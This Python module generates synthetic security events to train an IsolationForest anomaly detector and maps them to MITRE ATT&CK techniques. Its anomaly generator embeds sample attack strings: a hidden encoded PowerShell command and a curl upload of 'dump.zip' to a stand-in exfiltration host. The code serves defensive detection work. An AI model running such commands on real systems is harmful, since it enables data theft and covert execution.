from __future__ import annotations

import random
import time
import uuid
from dataclasses import dataclass
from datetime import datetime, timezone
from typing import Any

import numpy as np
import pandas as pd

USERS = [f"user_{i:03d}" for i in range(1, 81)]
HOSTS = [f"win-{i:02d}" for i in range(1, 31)]

NORMAL_CITIES = ("Tel Aviv", "Haifa", "Jerusalem", "Raanana", "Holon")
ANOMALY_CITIES = ("Lagos", "Caracas", "Tehran", "Shanghai", "Moscow")
ALL_CITIES = NORMAL_CITIES + ANOMALY_CITIES

NORMAL_DEVICES = ("windows", "macos", "android", "ios")
ANOMALY_DEVICES = ("rooted_android", "jailbroken_ios", "legacy_nt", "unknown_os")
ALL_DEVICES = NORMAL_DEVICES + ANOMALY_DEVICES

EVENT_TYPES = ("user_login", "process_start", "file_exfil")

CAT_FEATURES = ("city", "device", "event_type")
NUM_FEATURES = ("hour", "failed_logins_1h", "success", "bytes_out_kb", "encoded_cmd")
FEATURE_COLS = list(CAT_FEATURES) + list(NUM_FEATURES)

CITY_TO_IDX = {c: i for i, c in enumerate(ALL_CITIES)}
DEVICE_TO_IDX = {d: i for i, d in enumerate(ALL_DEVICES)}
EVENT_TYPE_TO_IDX = {e: i for i, e in enumerate(EVENT_TYPES)}


def epoch_ms() -> float:
    return time.time_ns() / 1_000_000.0


def _private_ip(rng: random.Random) -> str:
    return f"10.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"


def _public_ip(rng: random.Random) -> str:
    return f"{rng.randint(11, 220)}.{rng.randint(1, 254)}.{rng.randint(1, 254)}.{rng.randint(1, 254)}"


def generate_event(*, is_anomaly: bool = False, rng: random.Random | None = None) -> dict[str, Any]:
    """Generate a single synthetic Windows / authentication security event."""
    r = rng or random
    if not is_anomaly:
        event_type = r.choices(["user_login", "process_start"], weights=[0.65, 0.35], k=1)[0]
        hour = r.randint(8, 19)
        failed_logins = r.choice([0, 0, 0, 1, 1, 2])
        success = 1
        bytes_out_kb = round(r.uniform(10.0, 450.0), 1)
        encoded_cmd = 0
        process_name = r.choice(["notepad.exe", "chrome.exe", "outlook.exe"]) if event_type == "process_start" else None
        command_line = process_name
        city = r.choice(NORMAL_CITIES)
        device = r.choice(NORMAL_DEVICES)
        source_ip = _private_ip(r)
    else:
        attack_kind = r.choices(["brute_force", "encoded_ps", "exfil"], weights=[0.4, 0.35, 0.25], k=1)[0]
        hour = r.choice([0, 1, 2, 3, 4, 23])
        city = r.choice(ANOMALY_CITIES)
        device = r.choice(ANOMALY_DEVICES)
        source_ip = _public_ip(r)

        if attack_kind == "brute_force":
            event_type = "user_login"
            failed_logins = r.randint(6, 22)
            success = r.choice([0, 1])
            bytes_out_kb = round(r.uniform(20.0, 300.0), 1)
            encoded_cmd = 0
            process_name = None
            command_line = None
        elif attack_kind == "encoded_ps":
            event_type = "process_start"
            failed_logins = r.randint(3, 12)
            success = 1
            bytes_out_kb = round(r.uniform(150.0, 1800.0), 1)
            encoded_cmd = 1
            process_name = "powershell.exe"
            command_line = "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA"
        else:
            event_type = "file_exfil"
            failed_logins = r.randint(2, 10)
            success = 1
            bytes_out_kb = round(r.uniform(5500.0, 45000.0), 1)
            encoded_cmd = r.choice([0, 1])
            process_name = "curl.exe"
            command_line = "curl.exe -T dump.zip https://exfil.example.invalid"

    return {
        "event_id": str(uuid.uuid4()),
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "user": r.choice(USERS),
        "host": r.choice(HOSTS),
        "source_ip": source_ip,
        "event_type": event_type,
        "city": city,
        "device": device,
        "hour": hour,
        "failed_logins_1h": failed_logins,
        "success": success,
        "bytes_out_kb": bytes_out_kb,
        "encoded_cmd": encoded_cmd,
        "process_name": process_name,
        "command_line": command_line,
        "label_hint": int(is_anomaly),
    }


def build_training_dataset(
    normal_count: int = 4000,
    anomaly_count: int = 350,
    seed: int = 42,
) -> pd.DataFrame:
    """Build reproducible synthetic dataset for IsolationForest training."""
    rng = random.Random(seed)
    rows: list[dict[str, Any]] = []
    for _ in range(normal_count):
        rows.append(generate_event(is_anomaly=False, rng=rng))
    for _ in range(anomaly_count):
        rows.append(generate_event(is_anomaly=True, rng=rng))

    df = pd.DataFrame(rows).sample(frac=1.0, random_state=seed).reset_index(drop=True)
    return df


def map_mitre(event: dict[str, Any], predicted_anomaly: int) -> tuple[str, str]:
    """Map an enriched event to (MITRE tactic, MITRE technique)."""
    if int(event.get("encoded_cmd", 0)) == 1:
        return "TA0002:Execution", "T1059.001:PowerShell"
    if float(event.get("bytes_out_kb", 0.0)) >= 5000.0:
        return "TA0010:Exfiltration", "T1041:ExfilOverC2"
    if int(event.get("failed_logins_1h", 0)) >= 5:
        return "TA0006:CredentialAccess", "T1110:BruteForce"
    if predicted_anomaly == 1:
        return "TA0001:InitialAccess", "T1078:AnomalousAccount"
    return "BENIGN", "NONE"


@dataclass
class FastFeatureEncoder:
    """Fast NumPy float32 encoder that matches sklearn ColumnTransformer output 1-to-1."""

    num_means: np.ndarray
    num_scales: np.ndarray

    @property
    def n_features(self) -> int:
        return len(ALL_CITIES) + len(ALL_DEVICES) + len(EVENT_TYPES) + len(NUM_FEATURES)

    def transform_batch(self, events: list[dict[str, Any]]) -> np.ndarray:
        n = len(events)
        d_city = len(ALL_CITIES)
        d_dev = len(ALL_DEVICES)
        d_evt = len(EVENT_TYPES)
        num_offset = d_city + d_dev + d_evt

        out = np.zeros((n, self.n_features), dtype=np.float32)
        means = self.num_means
        scales = self.num_scales

        for i, ev in enumerate(events):
            ci = CITY_TO_IDX.get(ev.get("city", ""))
            if ci is not None:
                out[i, ci] = 1.0
            di = DEVICE_TO_IDX.get(ev.get("device", ""))
            if di is not None:
                out[i, d_city + di] = 1.0
            ei = EVENT_TYPE_TO_IDX.get(ev.get("event_type", ""))
            if ei is not None:
                out[i, d_city + d_dev + ei] = 1.0

            out[i, num_offset] = (float(ev.get("hour", 0)) - means[0]) / scales[0]
            out[i, num_offset + 1] = (float(ev.get("failed_logins_1h", 0)) - means[1]) / scales[1]
            out[i, num_offset + 2] = (float(ev.get("success", 0)) - means[2]) / scales[2]
            out[i, num_offset + 3] = (float(ev.get("bytes_out_kb", 0.0)) - means[3]) / scales[3]
            out[i, num_offset + 4] = (float(ev.get("encoded_cmd", 0)) - means[4]) / scales[4]

        return out
